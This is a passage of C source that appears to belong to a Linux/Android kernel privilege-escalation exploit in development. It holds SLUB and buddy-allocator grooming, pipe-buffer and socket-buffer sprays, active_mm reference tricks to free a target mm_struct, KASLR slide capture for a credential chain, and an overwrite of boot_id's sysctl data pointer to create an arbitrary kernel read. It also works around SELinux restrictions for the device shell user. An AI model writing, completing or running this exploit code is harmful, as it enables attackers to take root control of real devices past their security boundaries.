		long b2 = buddy_free_order(2), b3 = buddy_free_order(3),
		     b4 = buddy_free_order(4), b5 = buddy_free_order(5);
		printf("[s2] buddy before resize: order2=%ld order3=%ld "
		       "order4=%ld order5=%ld\n", b2, b3, b4, b5);
		fflush(stdout);
	}
	for (int i = 0; i < S2_PIPES_ORDER4 && i < g_s2_npipes; i++) {
		r[i] = fcntl(g_s2_pipe_fd[i][1], F_SETPIPE_SZ, 4 * 1024 * 1024);
		if (r[i] == 4 * 1024 * 1024) {
			resized++;
			n_order4++;
			bufs_per_pipe = 1024;
			buf_order = 4;
		}
	}
	printf("[s2] resized %d/%d pipes to 4 MiB (order-4 bufs)\n", n_order4,
	       g_s2_npipes < S2_PIPES_ORDER4 ? g_s2_npipes : S2_PIPES_ORDER4);
	/* Also try order-3 on a separate group: measured (s2v-r18 vs t2-full-r5)
	 * that the freed block merges into order-4 on some boots and stays an
	 * order-3 list entry on others (r5: order4 -16 with no +1 merge).  Both
	 * groups together cover both cases in one run; the hit pipe's index tells
	 * the parent which pipe_buffer count to use. */
	for (int i = S2_PIPES_ORDER4;
	     i < S2_PIPES_ORDER4 + S2_PIPES_ORDER3 && i < g_s2_npipes; i++) {
		r[i] = fcntl(g_s2_pipe_fd[i][1], F_SETPIPE_SZ, 2 * 1024 * 1024);
		if (r[i] == 2 * 1024 * 1024) {
			resized++;
			n_order3++;
		}
	}
	printf("[s2] resized %d pipes to 2 MiB (order-3 bufs)\n", n_order3);
	if (resized == 0) {
		/* Device fallback: pipe-max-size is 1 MiB and raising it needs
		 * CAP_SYS_RESOURCE, which uid 2000 does not have. */
		for (int i = 0; i < g_s2_npipes; i++) {
			r[i] = fcntl(g_s2_pipe_fd[i][1], F_SETPIPE_SZ,
				     1024 * 1024);
			if (r[i] == 1024 * 1024) {
				resized++;
				n_order2++;
				bufs_per_pipe = 256;
				buf_order = 2;
			}
		}
		printf("[s2] 4/2 MiB refused; resized %d/%d pipes to 1 MiB "
		       "(order-2 bufs)\n", n_order2, g_s2_npipes);
	}
	{
		long b2 = buddy_free_order(2), b3 = buddy_free_order(3),
		     b4 = buddy_free_order(4), b5 = buddy_free_order(5);
		printf("[s2] buddy after resize: order2=%ld order3=%ld "
		       "order4=%ld order5=%ld\n", b2, b3, b4, b5);
		fflush(stdout);
	}
	printf("[s2] S2-PIPES-ARMED resized=%d/%d bufs_per_pipe=%d "
	       "buf_order=%d (no kmalloc-16k cache: KMALLOC_SHIFT_HIGH=13)\n",
	       resized, g_s2_npipes, bufs_per_pipe, buf_order);
	fflush(stdout);
	{
		long pre = g_last_mm_slabs;
		long post = cache_slabs("mm_struct");
		long b3 = buddy_order3();
		int ok = (pre <= 0 || post <= 0) ? 1 : (post < pre);
		printf("[s2] discard-guard pre=%ld post=%ld ok=%d order3free=%ld\n",
		       pre, post, ok, b3);
		fflush(stdout);
		if (!ok) {
			printf("[s2] S2-DISCARD-FAILED (parent will fail closed)\n");
			fflush(stdout);
			s2 = 0;
		}
	}
	memset(&pkt, 0, sizeof pkt);
	pkt.s2 = s2;
	pkt.resized = resized;
	pkt.npipes = g_s2_npipes;
	pkt.n_order4 = n_order4;
	pkt.n_order3 = n_order3;
	pkt.n_order2 = n_order2;
	if (s2_child_send_pkt(&pkt) != 0)
		printf("[s2] SCM_RIGHTS send failed (standalone prototype mode)\n");
	fflush(stdout);
	/* Never close and never make another allocation-oriented syscall: the
	 * pipe bufs arrays now occupy the two order-2 halves of S2. */
	for (;;)
		pause();
}

/* QEMU-only discard guard (work/diag/GUARD-DISCARD.md).  g_last_mm_slabs is
 * refreshed by every report_mm_cache(); the tight spray is the allocation that
 * reclaims the discarded page, so if the mm_struct cache did not lose a slab
 * across that window the walk would run on a stale fake lock and panic
 * (measured: 2/7 of the QEMU grooms).  Unreadable counters (device) keep the
 * historical behaviour: g_reclaim_ok stays 1. */
/* Resolve one kernel symbol the way the current build allows: kallsyms when it
 * is compiled in and readable, otherwise link-time address + captured slide.
 * This is what makes the credential chain symbol-free -- the only thing it
 * consumes is the slide the fake-task capture produced. */
static int gl_sym_slide(const char *name, uint64_t link, uint64_t *out)
{
#ifndef GL_NO_KALLSYMS
	if (gl_ksym(name, out) == 0)
		return 0;
#endif
	if (g_cap_slide) {
		*out = link + g_cap_slide;
		return 0;
	}
	return -1;
}


static uint64_t g_gl_gadget;
static uint64_t g_gl_zero;
static uint64_t g_gl_ashmem_misc;
static uint64_t g_gl_core_pattern;
static uint64_t g_gl_random_table;
/* QEMU rehearsal only: runtime addresses read from kallsyms while still root,
 * kept for the capture cross-check (the capture itself runs as uid 2000, for
 * which /proc/kallsyms is unreadable).  Compiled out on the device build. */
#ifndef GL_NO_KALLSYMS
static uint64_t g_cap_rt_sched;
static uint64_t g_cap_text_rt;
#endif

/* struct ctl_table random_table[5] is the boot_id entry in this build; its
 * .data field is what proc_do_uuid() dereferences, so writing a data pointer
 * there turns /proc/sys/kernel/random/boot_id into an arbitrary 16-byte read.
 * Measured from the build: random_table[5].data is at +5*0x40+0x08. */
#define GL_BOOTID_SLOT 0x148u

static void gl_dump_bootid(const char *tag)
{
    char b[128];
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    ssize_t n = -1;
    b[0] = 0;
    if (fd >= 0) {
        n = read(fd, b, sizeof(b) - 1);
        close(fd);
    }
    if (n > 0) {
        b[n] = 0;
        printf("[gl] boot_id(%s) = %s", tag, b);
    } else {
        printf("[gl] boot_id(%s) read failed errno=%d\n", tag, errno);
    }
    fflush(stdout);
}

#define PAGE_SIZE_BYTES 4096u
#define SLABINFO_BUFFER_BYTES (256u * 1024u)
#define MAX_HELD_PROCESSES 4096
#ifndef SPRAY_SOCKS
#define SPRAY_SOCKS 32
#endif
/* Upper bound on burst datagrams; one datagram pins one 4 KiB page. */
#ifndef SPRAY_BURST_MAX
#define SPRAY_BURST_MAX 512
#endif
#define SPRAY_PER_SOCKET 8
#ifndef SPRAY_BYTES
#define SPRAY_BYTES 3776
#endif
#define SKB_SHARED_BYTES 0x140
#ifndef GL_SEED_SLABS
#define SEED_SLABS 16
#else
/* Device path: the natural SLUB drain needs more than s->cpu_partial (13 for a
 * 896-byte object) slabs to go full -> empty in one release round, so the seed
 * wave has to be deeper than the fops-era groom. */
#define SEED_SLABS GL_SEED_SLABS
#endif
#define POST_FREE_HOLD_SECONDS 150
/* How many side-channel attempts to make inside one boot.  Each attempt costs
 * roughly 3-5 minutes under TCG (scan + teardown + rebuild + 252-base search),
 * so this is sized for the QEMU timeout, not for taste. */
#define KSNITCH_MAX_ATTEMPTS 5

/* Read the mm_struct cache counters.
 *
 * QEMU: sysfs /sys/kernel/slab/mm_struct/<field> (0644) is readable.
 * Device (GL_DEVICE_BUILD): every attribute under /sys/kernel/slab/mm_struct/
 * is denied by SELinux, while /proc/slabinfo is world-readable and carries the
 * same cache-wide numbers: mm/slub.c get_slabinfo() sets num_objs from
 * n->total_objects and num_slabs from sum(node_nr_slabs), the same source as
 * sysfs total_objects/slabs.  The device path reads /proc/slabinfo through one
 * cached fd (opened at the first report, well before the release window) and
 * parses all fields from a single read; no file is opened inside the reclaim
 * window.  "object_size" is intentionally not mapped: slabinfo's objsize is
 * s->size (896), not sysfs object_size (864).  partial/objects_partial/
 * cpu_slabs have no /proc equivalent (return -1).
 */
#if defined(GL_DEVICE_BUILD) || defined(GL_R6_CAPTURE_PREP)
struct mm_slabinfo {
    long active_objs, num_objs, objsize, objperslab, pagesperslab;
    long active_slabs, num_slabs;
    int ok;
};
static int g_mm_slabinfo_fd = -1;
static char g_mm_slabinfo_buf[65536];
static int mm_slabinfo_read(struct mm_slabinfo *out)
{
    memset(out, 0, sizeof(*out));
    if (g_mm_slabinfo_fd < 0) {
        g_mm_slabinfo_fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
        if (g_mm_slabinfo_fd < 0)
            return -1;
    }
    if (lseek(g_mm_slabinfo_fd, 0, SEEK_SET) < 0)
        return -1;
    size_t used = 0;
    while (used + 1 < sizeof(g_mm_slabinfo_buf)) {
        ssize_t n = read(g_mm_slabinfo_fd, g_mm_slabinfo_buf + used,
                         sizeof(g_mm_slabinfo_buf) - used - 1);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            break;
        used += (size_t)n;
    }
    if (used == 0)
        return -1;
    g_mm_slabinfo_buf[used] = '\0';
    for (char *line = strtok(g_mm_slabinfo_buf, "\n"); line;
         line = strtok(NULL, "\n")) {
        char name[64];
        long a, n, o, op, pp, as, ns;
        if (sscanf(line, "%63s %ld %ld %ld %ld %ld", name, &a, &n, &o, &op,
                   &pp) != 6 || strcmp(name, "mm_struct") != 0)
            continue;
        char *sd = strstr(line, ": slabdata ");
        if (!sd || sscanf(sd, ": slabdata %ld %ld", &as, &ns) < 2)
            return -1;
        out->active_objs = a;
        out->num_objs = n;
        out->objsize = o;
        out->objperslab = op;
        out->pagesperslab = pp;
        out->active_slabs = as;
        out->num_slabs = ns;
        out->ok = 1;
        return 0;
    }
    return -1;
}
static long mm_slabinfo_field(const char *field)
{
    struct mm_slabinfo mi;
    if (mm_slabinfo_read(&mi) != 0)
        return -1;
    if (strcmp(field, "slabs") == 0)
        return mi.num_slabs;
    if (strcmp(field, "total_objects") == 0)
        return mi.num_objs;
    if (strcmp(field, "objects") == 0)
        return mi.active_objs;
    if (strcmp(field, "objs_per_slab") == 0)
        return mi.objperslab;
    if (strcmp(field, "pages_per_slab") == 0)
        return mi.pagesperslab;
    return -1;
}
#endif

static long slab_sysfs(const char *field)
{
#if defined(GL_DEVICE_BUILD) || defined(GL_R6_CAPTURE_PREP)
    return mm_slabinfo_field(field);
#else
    char path[128];
    snprintf(path, sizeof path, "/sys/kernel/slab/mm_struct/%s", field);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    char buf[64] = {0};
    ssize_t n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return -1;
    return strtol(buf, NULL, 10);
#endif
}

/* Report the mm_struct cache state.
 *
 * On QEMU the numbers come from /sys/kernel/slab/mm_struct (below).  On the
 * device SELinux denies that directory but /proc/slabinfo is readable; its
 * num_objs and slabdata num_slabs are the same cache-wide counters
 * (396 = 11 * 36 on the HMA device), so GL_DEVICE_BUILD reads them through
 * mm_slabinfo_read() instead.  (The old note that num_objs was "per-slab" was
 * wrong; see mm/slub.c get_slabinfo().)  Sysfs fields:
 *
 *   total_objects   objects across the whole cache
 *   slabs           number of slabs in the cache
 *   partial         slabs currently on the node partial list
 *   objects_partial free objects on those partial slabs
 *   cpu_slabs       slabs held by per-CPU caches
 *   min_partial     5 here -- SLUB keeps up to this many empty slabs instead of
 *                   returning them to the page allocator
 */

/* Force every CPU to schedule something else.
 *
 * GDB (work/diag/gdbout.txt) read the leaked mm at the end of the free phase
 * and found mm_users=0 but mm_count=8 -- exactly one grab per vCPU.  Those are
 * active_mm references: a CPU that ran a kernel thread (kworker, ksoftirqd,
 * swapper) while this mm was the current one keeps a grab on it until it
 * switches away.  mm_struct is therefore NOT freed when the owning task exits,
 * which is why every slab counter stayed byte-identical across the whole
 * reclaim sequence (work/logs/r50-diag-r4.log).
 *
 * A task that sleeps on a CPU makes that CPU pick another task, and switching
 * away drops the borrowed reference.  So park one short-lived thread per CPU. */

/* The cpu the whole groom is pinned to.  The per-CPU partial chain is
 * per-cpu, so both the freeze and the drain must happen here. */
#ifndef GL_GROOM_CPU
#define GL_GROOM_CPU 2
#endif

/* Where the post-discard xattr spray keeps its files.  On the device mount(2)
 * is denied for the shell domain, so the device build overrides this with a
 * directory that already lives on /data. */
#ifndef GL_XATTR_DIR
#define GL_XATTR_DIR "/tmp/xattrspray"
#endif

/* Ballast children for the fixed-geometry groom (see the discard-condition
 * comment there).  540 = fifteen slabs, so freeing every second one leaves fifteen
 * partial pages against a min_partial of five. */
#ifndef GL_BURN
#ifndef GL_KS_ATTEMPTS
#define GL_KS_ATTEMPTS 3
#endif

/* Parent-side wait for one ksnitch child's whole internal attempt loop.
 * Under fixed geometry the outer A retry is disabled, and a TCG full scan can
 * take ~340s per attempt (3 attempts => ~1020s plus teardown).  1500s covers
 * that; the non-fixed harness keeps the old 300s budget. */
#ifndef GL_KS_WAIT_MS
#ifdef GL_FIXED_GEOM
#define GL_KS_WAIT_MS 1500000
#else
#define GL_KS_WAIT_MS 300000
#endif
#endif

#define GL_BURN 720
#endif

#ifndef GL_BALLAST
#ifdef GL_FIXED_GEOM
/* 32 full slabs: 13 prefill pushes + 16 drain pushes + 3 spare.
 * The old 576 (16 slabs) could only supply 13 prefill + 3 drain pushes
 * because the s=13..25 indices ran past the array. */
#define GL_BALLAST 1152
#else
#define GL_BALLAST 576
#endif
#endif
/* Fixed-geometry drain recipe, derived from put_cpu_partial()'s pobjects
 * arithmetic: phase A drains the chain (14 single-object pushes make
 * pobjects = 14 > cpu_partial, so unfreeze_partials() runs), the target then
 * freezes onto an empty chain (pobjects = 1), and 14 more pushes bring
 * pobjects past 13 again -- that drain is the one that carries the target onto
 * the node partial list, where emptying it discards it. */
/* The recipe validated in notes/CURRENT-STATE.md (g2-prefill-r1):
 *   prefill 13 pushes -> freeze the target (push #14) -> ONE more push, whose
 *   pre-insertion pobjects (14) exceeds cpu_partial (13) and therefore drains,
 *   carrying the target -- still at the head of the per-CPU chain -- onto the
 *   node partial list -> empty it immediately.
 * Any allocation in that window pops the chain head (___slab_alloc() 2828-2832)
 * and the drain never sees the target, which is what the larger push counts
 * tried in gl-unixprobeq-r7..r14 ran into. */
#ifndef GL_FIXED_PREFILL
#define GL_FIXED_PREFILL 13
#endif
#ifndef GL_FIXED_DRAIN_PUSHES
/* put_cpu_partial() compares oldpage->pobjects (the chain BEFORE the new page is
 * inserted) against cpu_partial, so N pushes reach pobjects == N but the drain
 * only fires while inserting push N+1.  After any insertion pobjects <= 14, so
 * 16 further pushes guarantee at least one drain even if every prefill push was
 * lost.  16 leaves margin over the 15 needed. */
/* The drain only fires when the chain's accumulated free-object count exceeds
 * cpu_partial at an insertion.  A prefill free that lands in a page which was
 * already partial does NOT freeze it and contributes nothing, so relying on 13
 * prefills + 1 push leaves the count short about 40% of the time -- that is the
 * exact correlation measured across gl-unixprobeq-r24..r30: every run without a
 * discard had `slabs` unchanged, every hit had `slabs -1`.  Pushing 13 more
 * times after the freeze makes the threshold reachable even when half of the
 * prefills contribute nothing; whichever push crosses it drains the chain with
 * the target on it. */
#define GL_FIXED_DRAIN_PUSHES 16
#endif

#ifndef GL_MIN_SLOT
#define GL_MIN_SLOT 30
#endif

/* Keep every CPU busy with a *user* task while the leaker dies.
 *
 * Order matters.  mm_count only drops to zero if no CPU still has the dying mm
 * as its active_mm, and a CPU picks up that borrow when it runs a kernel thread
 * while the mm is current.  Churning only AFTER the kill (the earlier attempt,
 * work/diag/gdbout2.txt: mm_count 8 -> 1) leaves the exit window uncovered, so
 * one CPU can grab the reference and hold it indefinitely.
 *
 * Occupying all CPUs with our own user threads first means switching to them
 * makes each CPU drop whatever it borrowed, and during the exit the CPUs are
 * already running our mm instead of the leaker's. */
static volatile int g_occ_stop;
static int g_child_sweep;   /* set before fork: child should drop inherited fds */
static int g_offline_diag;

static void *cpu_occupier(void *arg)
{
    long cpu = (long)arg;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % CPU_SETSIZE, &set);
    sched_setaffinity(0, sizeof(set), &set);
    while (!__atomic_load_n(&g_occ_stop, __ATOMIC_ACQUIRE)) {
        sched_yield();
        usleep(500);
    }
    return NULL;
}

static int occ_start(pthread_t *tids, long ncpu)
{
    __atomic_store_n(&g_occ_stop, 0, __ATOMIC_RELEASE);
    int made = 0;
    for (long i = 0; i < ncpu; i++)
        if (pthread_create(&tids[made], NULL, cpu_occupier, (void *)i) == 0)
            made++;
    return made;
}

static void *active_mm_yielder(void *arg)
{
    long cpu = (long)arg;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % CPU_SETSIZE, &set);
    sched_setaffinity(0, sizeof(set), &set);
    for (int i = 0; i < 8; i++) {
        sched_yield();
        usleep(1000);
    }
    return NULL;
}

/* Churn one cpu at a time, groom cpu LAST.
 *
 * The object is only freed by the *last* mmdrop(), and free_mm() runs on the
 * cpu that executes it.  free_mm() -> kmem_cache_free() is also the first free
 * of a full slab, i.e. the freeze, and SLUB's frozen list is per-cpu.  So the
 * cpu that happens to run the last mmdrop decides which cpu's partial chain
 * the target slab lands on; a drain on any other cpu can never see it.
 *
 * Running the yielders one at a time and finishing with the groom cpu makes
 * that cpu's chain the one that receives the freeze. */
static void drop_active_mm(void)
{
    long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
    if (ncpu < 1)
        ncpu = 1;
    if (ncpu > 64)
        ncpu = 64;
    for (int round = 0; round < 40; round++) {
        for (long i = 0; i <= ncpu; i++) {
            long cpu = (i == ncpu) ? GL_GROOM_CPU : i; /* groom cpu last */
            if (cpu >= ncpu)
                continue;
            pthread_t t;
            if (pthread_create(&t, NULL, active_mm_yielder, (void *)cpu) != 0)
                continue;
            pthread_join(t, NULL);
        }
        usleep(30000);
    }
}

/* Free order-3 blocks, summed over zones, from /proc/buddyinfo.
 *
 * Used only as a diagnostic: it shows whether the 32 KiB datagrams really turn
 * into order-3 page allocations (a 32448-byte datagram plus skb_shared_info is
 * exactly one 32 KiB block), and whether the discarded mm_struct slab changes
 * the count. */
static long buddy_free_order(int order)
{
    int fd = open("/proc/buddyinfo", O_RDONLY | O_CLOEXEC);
    char b[4096];
    ssize_t n;
    long total = 0;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    b[n] = 0;
    for (char *line = strtok(b, "\n"); line; line = strtok(NULL, "\n")) {
        /* "Node 0, zone   DMA    1    1    1 ..." -- first integer is order 0 */
        char *p = strstr(line, "zone");
        int col = 0;
        if (!p)
            continue;
        for (char *tok = strtok(p, " "); tok; tok = strtok(NULL, " ")) {
            if (tok[0] < '0' || tok[0] > '9')
                continue;
            if (col == order)
                total += strtol(tok, NULL, 10);
            col++;
        }
    }
    return total;
}

static long buddy_order3(void) { return buddy_free_order(3); }

static void report_mm_cache(const char *tag)
{
#if defined(GL_DEVICE_BUILD) || defined(GL_R6_CAPTURE_PREP)
    struct mm_slabinfo mi;
    long tobj, slabs, part = -1, opart = -1, cslabs = -1;
    if (mm_slabinfo_read(&mi) == 0) {
        tobj = mi.num_objs;
        slabs = mi.num_slabs;
        g_last_mm_objects = mi.active_objs;
    } else {
        tobj = slabs = -1;
        g_last_mm_objects = -1;
    }
#else
    long tobj = slab_sysfs("total_objects");
    long slabs = slab_sysfs("slabs");
    long part = slab_sysfs("partial");
    long opart = slab_sysfs("objects_partial");
    long cslabs = slab_sysfs("cpu_slabs");
    g_last_mm_objects = -1;
#endif

    g_last_mm_slabs = slabs;
    g_last_mm_total = tobj;
    printf("[reclaim] %s: total_objects=%ld slabs=%ld partial=%ld "
           "objects_partial=%ld cpu_slabs=%ld\n",
           tag, tobj, slabs, part, opart, cslabs);
    fflush(stdout);
}


/* ---- R6 capture preparation (accepted plan rev5.4) ----------------------
 * Everything in this section is compiled only into the R6 capture targets.
 * The fixed-window orchestration lives inline in main(); these helpers provide
 * the cached /proc parsers, socket plumbing and fail-closed checks. */
#ifdef GL_R6_CAPTURE_PREP

#ifndef GL_R6_CAP_LEN
#define GL_R6_CAP_LEN 36544
#endif
#ifndef GL_R6_CAP_FRAG_OFF
#define GL_R6_CAP_FRAG_OFF 3776
#endif
#ifndef GL_R6_DRAIN_LEN
#define GL_R6_DRAIN_LEN 3776
#endif
#ifndef GL_R6_TPL_LEN
#define GL_R6_TPL_LEN 0xA00
#endif
#ifndef GL_R6_CAP_PAYLOAD_MAX
#define GL_R6_CAP_PAYLOAD_MAX 36544
#endif
#ifndef GL_R6_WARM_PAIRS
#define GL_R6_WARM_PAIRS 8
#endif
#ifndef GL_R6_DRAIN_PAIRS_MAX
#define GL_R6_DRAIN_PAIRS_MAX 128
#endif
#ifndef GL_R6_DRAIN_TRUESIZE
#define GL_R6_DRAIN_TRUESIZE 5120
#endif
#ifndef SO_PEEK_OFF
#define SO_PEEK_OFF 42
#endif

#define GL_R6_REF_COUNT 70
#define GL_R6_BALLAST_REF 16

_Static_assert(GL_R6_CAP_LEN == 36544, "R6 stream capture length");
_Static_assert(GL_R6_CAP_FRAG_OFF == 3776, "R6 head/frag split");
_Static_assert(GL_R6_DRAIN_LEN == 3776, "R6 drain datagram length");
_Static_assert(GL_R6_TPL_LEN == 0xA00, "R6 compact template length");
_Static_assert(GL_R6_WARM_PAIRS == 8, "R6 prewarm routing");
_Static_assert(GL_R6_CAP_FRAG_OFF + 32768 == GL_R6_CAP_LEN,
               "R6 stream frag covers 8 pages");
_Static_assert(GL_R6_CAP_FRAG_OFF + 7 * 4096 + GL_R6_TPL_LEN <= GL_R6_CAP_LEN,
               "R6 last template copy fits in stream payload");

#ifdef GL_R7_TPL_CAPTURE
#ifndef GL_R7_TPL_MSGS_MAX
#define GL_R7_TPL_MSGS_MAX 2048
#endif
_Static_assert(GL_R6_TPL_LEN <= GL_R6_DRAIN_LEN,
               "R7 template fits 3776B dgram object");
_Static_assert(GL_R6_DRAIN_LEN == 0xEC0,
               "R7 dgram object end == skb_shared_info offset");
_Static_assert(GL_R6_CAP_LEN >= GL_R6_DRAIN_LEN,
               "R7 reuses R6 cap buffer for 3776B template");
static long g_r7_tpl_msgs;
static long g_r7_tpl_groups;
static long g_r7_tpl_f4k_delta;
#endif

/* Static buffers: cap/drain are mlocked in the fixed window; peek is a
 * separate readback buffer (never aliases cap_payload). */
static unsigned char r6_cap_payload[GL_R6_CAP_LEN] __attribute__((aligned(4096)));
static unsigned char r6_drain_payload[GL_R6_DRAIN_LEN] __attribute__((aligned(4096)));
static unsigned char r6_peek_buf[GL_R6_CAP_LEN];
static unsigned char r6_warm_payload[128];
static unsigned char r6_recv128[128];
static unsigned char r6_warm_buf[1024];
static unsigned char r6_seed_rx[GL_R6_DRAIN_LEN];
#ifndef GL_DEVICE_BUILD
static unsigned char r6_test_48k[48832];
static int r6_test_o3_pair[2][2] = {{-1, -1}, {-1, -1}};
static int r6_test_o3_idx;
#endif

static int r6_warm[GL_R6_WARM_PAIRS][2];
static int r6_seed[2];
static int r6_seeddummy[2];
static int r6_cap[2];
static int r6_drain[GL_R6_DRAIN_PAIRS_MAX][2];
static int r6_drain_n;
static long g_r6_hh0 = -1;
static long g_r6_sndbuf = -1;
static int g_r6_a_path_fd = -1;
static int open_mem(pid_t pid);
static int g_r6_ref_path_fd[GL_R6_REF_COUNT];
static int g_r6_ballast_path_fd[GL_R6_BALLAST_REF];
static long r6_drain_per_sock_cap;
static long r6_drain_msgs;
static long r6_drain_next;
static long r6_drain_sock_sent[GL_R6_DRAIN_PAIRS_MAX];

#ifdef GL_R9_SUPERVISOR
static int r9_retry_code(int r8code);
static void r9_retry_exit(int r8code) __attribute__((noreturn));
#else
#define r9_retry_code(x) (x)
#define r9_retry_exit(x) exit(x)
#endif

static void r6_abortf(int code, const char *tag, const char *fmt, ...)
    __attribute__((noreturn, format(printf, 3, 4)));
static void r6_abortf(int code, const char *tag, const char *fmt, ...)
{
	printf("[reclaim] %s: ", tag);
	va_list ap;
	va_start(ap, fmt);
	vprintf(fmt, ap);
	va_end(ap);
	printf("\n");
	fflush(stdout);
#ifndef GL_R9_SUPERVISOR
	exit(code);
#else
	/* R9: only the R6 capture/prep abort codes (5/6) are pre-walk retryable;
	 * r9_retry_code() also refuses 42 once glstage/CMP was entered. */
	r9_retry_exit(code);
#endif
}

struct r6_slab_cache {
	long active_objs, num_objs, objsize, objperslab, pagesperslab;
	long active_slabs, num_slabs;
	int ok;
};
struct r6_slab_snap {
	struct r6_slab_cache mm, skbuff, dma4k, dma8k;
};
static int g_r6_slab_fd = -1;
static char g_r6_slab_buf[65536];

static int r6_slab_read(struct r6_slab_snap *out)
{
	memset(out, 0, sizeof(*out));
	if (g_r6_slab_fd < 0) {
		g_r6_slab_fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
		if (g_r6_slab_fd < 0)
			return -1;
	}
	if (lseek(g_r6_slab_fd, 0, SEEK_SET) < 0)
		return -1;
	size_t used = 0;
	while (used + 1 < sizeof(g_r6_slab_buf)) {
		ssize_t n = read(g_r6_slab_fd, g_r6_slab_buf + used,
				 sizeof(g_r6_slab_buf) - used - 1);
		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		if (n == 0)
			break;
		used += (size_t)n;
	}
	if (used == 0 || used + 1 >= sizeof(g_r6_slab_buf))
		return -1;
	g_r6_slab_buf[used] = '\0';
	char *save = NULL;
	for (char *line = strtok_r(g_r6_slab_buf, "\n", &save); line;
	     line = strtok_r(NULL, "\n", &save)) {
		char name[64];
		long a, n, o, op, pp, as, ns;
		struct r6_slab_cache *dst = NULL;
		if (sscanf(line, "%63s %ld %ld %ld %ld %ld", name, &a, &n, &o,
			   &op, &pp) != 6)
			continue;
		if (!strcmp(name, "mm_struct"))
			dst = &out->mm;
		else if (!strcmp(name, "skbuff_head_cache"))
			dst = &out->skbuff;
		else if (!strcmp(name, "dma-kmalloc-4k"))
			dst = &out->dma4k;
		else if (!strcmp(name, "dma-kmalloc-8k"))
			dst = &out->dma8k;
		else
			continue;
		char *sd = strstr(line, ": slabdata ");
		if (!sd || sscanf(sd, ": slabdata %ld %ld", &as, &ns) < 2)
			continue;
		dst->active_objs = a;
		dst->num_objs = n;
		dst->objsize = o;
		dst->objperslab = op;
		dst->pagesperslab = pp;
		dst->active_slabs = as;
		dst->num_slabs = ns;
		dst->ok = 1;
	}
	return 0;
}

static int r6_f4k_calc(const struct r6_slab_cache *c, long *out)
{
	if (!c->ok)
		return -1;
	long diff = 8 * c->num_slabs - c->num_objs;
	if (diff < 0 || (diff % 7) != 0)
		return -1;
	*out = diff / 7;
	return 0;
}

static long r6_cache_free(const struct r6_slab_cache *c)
{
	return c->num_objs - c->active_objs;
}

struct r6_zone_snap {
	int ok;
	char name[16];
	long free_p, min, low, high, managed, hh, cma, reserve;
	int have_free, have_min, have_low, have_high, have_managed, have_hh,
	    have_cma, have_prot;
	long pcp_count[64], pcp_high[64], pcp_batch[64], pcp_thresh[64];
	unsigned long long seen_count, seen_high, seen_batch, seen_thresh;
};
static int g_r6_zone_fd = -1;
static char g_r6_zone_buf[65536];

static char *r6_skipws(char *p)
{
	while (*p == ' ' || *p == '\t')
		p++;
	return p;
}

static int r6_zone_read(struct r6_zone_snap *out)
{
	memset(out, 0, sizeof(*out));
	if (g_r6_zone_fd < 0) {
		g_r6_zone_fd = open("/proc/zoneinfo", O_RDONLY | O_CLOEXEC);
		if (g_r6_zone_fd < 0)
			return -1;
	}
	if (lseek(g_r6_zone_fd, 0, SEEK_SET) < 0)
		return -1;
	size_t used = 0;
	while (used + 1 < sizeof(g_r6_zone_buf)) {
		ssize_t n = read(g_r6_zone_fd, g_r6_zone_buf + used,
				 sizeof(g_r6_zone_buf) - used - 1);
		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		if (n == 0)
			break;
		used += (size_t)n;
	}
	if (used == 0 || used + 1 >= sizeof(g_r6_zone_buf))
		return -1;
	g_r6_zone_buf[used] = '\0';

	struct r6_zone_snap cur;
	memset(&cur, 0, sizeof(cur));
	int in_zone = 0, populated = 0, bad_zone = 0, cur_cpu = -1;
	char *save = NULL;
	for (char *line = strtok_r(g_r6_zone_buf, "\n", &save); line;
	     line = strtok_r(NULL, "\n", &save)) {
		char *ln = r6_skipws(line);
		if (!strncmp(ln, "Node ", 5)) {
			if (in_zone && cur.managed > 0) {
				populated++;
				if (strcmp(cur.name, "DMA") != 0)
					bad_zone = 1;
				*out = cur;
			}
			memset(&cur, 0, sizeof(cur));
			int node;
			char zn[15];
			if (sscanf(ln, "Node %d, zone %14s", &node, zn) == 2)
				snprintf(cur.name, sizeof(cur.name), "%s", zn);
			in_zone = 1;
			cur_cpu = -1;
			continue;
		}
		if (!in_zone)
			continue;
		if (!strncmp(ln, "pages free", 10)) {
			if (sscanf(ln + 10, "%ld", &cur.free_p) == 1)
				cur.have_free = 1;
		} else if (!strncmp(ln, "min", 3) &&
			   (ln[3] == ' ' || ln[3] == '\t')) {
			if (sscanf(ln + 3, "%ld", &cur.min) == 1)
				cur.have_min = 1;
		} else if (!strncmp(ln, "low", 3) &&
			   (ln[3] == ' ' || ln[3] == '\t')) {
			if (sscanf(ln + 3, "%ld", &cur.low) == 1)
				cur.have_low = 1;
		} else if (!strncmp(ln, "high", 4) &&
			   (ln[4] == ' ' || ln[4] == '\t')) {
			if (sscanf(ln + 4, "%ld", &cur.high) == 1)
				cur.have_high = 1;
		} else if (!strncmp(ln, "managed", 7)) {
			if (sscanf(ln + 7, "%ld", &cur.managed) == 1)
				cur.have_managed = 1;
		} else if (!strncmp(ln, "nr_highatomic", 13)) {
			if (sscanf(ln + 13, "%ld", &cur.hh) == 1)
				cur.have_hh = 1;
		} else if (!strncmp(ln, "nr_free_cma", 11)) {
			if (sscanf(ln + 11, "%ld", &cur.cma) == 1)
				cur.have_cma = 1;
		} else if (!strncmp(ln, "protection:", 11)) {
			char *q = strchr(ln, '(');
			long mx = 0;
			int first = 1;
			while (q && *q) {
				q++;
				if (*q == '\0' || *q == ')')
					break;
				char *end = NULL;
				long v = strtol(q, &end, 10);
				if (end == q) {
					q++;
					continue;
				}
				if (first || v > mx)
					mx = v;
				first = 0;
				q = end;
			}
			cur.reserve = mx;
			cur.have_prot = 1;
		} else if (!strncmp(ln, "cpu:", 4)) {
			int cpu;
